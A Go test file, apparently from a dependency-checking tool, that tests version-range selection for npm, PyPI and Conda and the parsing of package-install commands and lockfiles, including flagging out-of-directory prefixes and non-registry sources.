	versions := []string{"0.9.0", "1.0.0", "1.2.3", "1.2.9", "1.3.0", "1.9.9", "2.0.0-beta.1", "2.0.0", "2.1.0", "3.0.0rc1"}
	tests := []struct {
		eco       Ecosystem
		spec      string
		preferred string
		want      string
	}{
		{eco: EcosystemNPM, spec: "^1.2.3", preferred: "2.1.0", want: "1.9.9"},
		{eco: EcosystemNPM, spec: "~1.2.3", preferred: "2.1.0", want: "1.2.9"},
		{eco: EcosystemNPM, spec: "1.x", preferred: "2.1.0", want: "1.9.9"},
		{eco: EcosystemNPM, spec: ">=1.0.0 <1.3", preferred: "2.1.0", want: "1.2.9"},
		{eco: EcosystemNPM, spec: "^2", preferred: "2.1.0", want: "2.1.0"},
		{eco: EcosystemNPM, spec: "^0.9.0 || ^1.0.0", preferred: "2.1.0", want: "1.9.9"},
		{eco: EcosystemNPM, spec: "1.0.0 - 1.2", preferred: "2.1.0", want: "1.2.9"},
		{eco: EcosystemPyPI, spec: ">=1.2,<2", preferred: "2.1.0", want: "1.9.9"},
		{eco: EcosystemPyPI, spec: "~=1.2.3", preferred: "2.1.0", want: "1.2.9"},
		{eco: EcosystemPyPI, spec: "==1.2.*", preferred: "2.1.0", want: "1.2.9"},
		{eco: EcosystemPyPI, spec: "!=2.1.0", preferred: "2.1.0", want: "2.0.0"},
		{eco: EcosystemPyPI, spec: "^1.2", preferred: "2.1.0", want: "1.9.9"},
		{eco: EcosystemConda, spec: "=1.2", preferred: "2.1.0", want: "1.2.9"},
		{eco: EcosystemPyPI, spec: ">5", preferred: "2.1.0", want: ""},
	}
	for _, tt := range tests {
		t.Run(string(tt.eco)+" "+tt.spec, func(t *testing.T) {
			r, ok := rangeFor(tt.eco, tt.spec)
			require.True(t, ok)

			got, _ := r.pick(versions, tt.preferred)

			require.Equal(t, tt.want, got)
		})
	}
}

func TestSelectedInstallInputs(t *testing.T) {
	dir := t.TempDir()
	require.NoError(t, os.Mkdir(filepath.Join(dir, "app"), 0o700))
	for name, contents := range map[string]string{
		"package.json":          `{"dependencies":{"root":"1.0.0"}}`,
		"package-lock.json":     `{"packages":{"node_modules/root":{"version":"1.0.0"}}}`,
		"pyproject.toml":        "[project]\ndependencies = ['root==1.0.0']\n",
		"environment.yml":       "dependencies:\n  - root=1.0.0\n",
		"Pipfile":               "[packages]\nselected = '==1.2.3'\n",
		"app/package.json":      `{"dependencies":{"selected":"^1.0.0"}}`,
		"app/package-lock.json": `{"packages":{"node_modules/selected":{"version":"1.2.3"}}}`,
		"app/pyproject.toml":    "[project]\ndependencies = ['selected==1.2.3']\n",
		"app/requirements.txt":  "selected==1.2.3\n",
		"app/environment.yaml":  "dependencies:\n  - selected=1.2.3\n",
	} {
		require.NoError(t, os.WriteFile(filepath.Join(dir, name), []byte(contents), 0o600))
	}
	for _, command := range []string{
		"npm --prefix app ci", "npm ci --prefix=app", "pnpm -C app install",
		"yarn --cwd app install", "uv sync --project app", "poetry --directory app install",
		"pipenv sync", "uv pip sync app/requirements.txt", "conda env create -f app/environment.yaml",
	} {
		for _, ps := range []bool{false, true} {
			pkgs, ok := InstallPackages(command, dir, ps)
			require.True(t, ok, command)
			require.Len(t, pkgs, 1, command)
			require.Equal(t, "selected", pkgs[0].Name, command)
			require.Empty(t, pkgs[0].Problem, command)
			if command == "npm --prefix app ci" || command == "npm ci --prefix=app" {
				require.Equal(t, "1.2.3", pkgs[0].Version, command)
			}
		}
	}
	for _, command := range []string{"npm --prefix ../outside ci", "npm --prefix app --prefix . ci", "npm ci --workspace app", "conda env create --file other.yaml"} {
		pkgs, ok := InstallPackages(command, dir, false)
		require.True(t, ok, command)
		require.Len(t, pkgs, 1, command)
		require.NotEmpty(t, pkgs[0].Problem, command)
	}

	require.NoError(t, os.Remove(filepath.Join(dir, "package-lock.json")))
	for _, command := range []string{"yarn", "yarn install"} {
		pkgs, ok := InstallPackages(command, dir, false)
		require.True(t, ok)
		require.Equal(t, []Package{{Ecosystem: EcosystemNPM, Name: "root", Version: "1.0.0", Spec: "1.0.0"}}, pkgs)
	}
	for _, command := range []string{"yarn --version", "command -v yarn"} {
		_, ok := InstallPackages(command, dir, false)
		require.False(t, ok)
	}
}

func TestCILockRetainsUnresolvedInputs(t *testing.T) {
	dir := t.TempDir()
	for name, contents := range map[string]string{
		"package.json":      `{"dependencies":{"a":"^2","b":"github:example/project","c":"^1","d":"^1"}}`,
		"package-lock.json": `{"packages":{"node_modules/a":{"version":"1.2.3"},"node_modules/b":{"version":"1.2.3"},"node_modules/a/node_modules/c":{"version":"1.2.3"},"node_modules/d":{"version":"1.2.3","resolved":"https://example.org/archive"}}}`,
	} {
		require.NoError(t, os.WriteFile(filepath.Join(dir, name), []byte(contents), 0o600))
	}
	pkgs, ok := InstallPackages("npm ci", dir, false)
	require.True(t, ok)
	require.Len(t, pkgs, 8)
	require.Contains(t, pkgs, Package{Ecosystem: EcosystemNPM, Name: "b", Spec: "github:example/project", Problem: problemNotRegistry})
	require.Contains(t, pkgs, Package{Ecosystem: EcosystemNPM, Name: "d", Spec: "1.2.3", Version: "1.2.3", Problem: problemOtherSource})
}
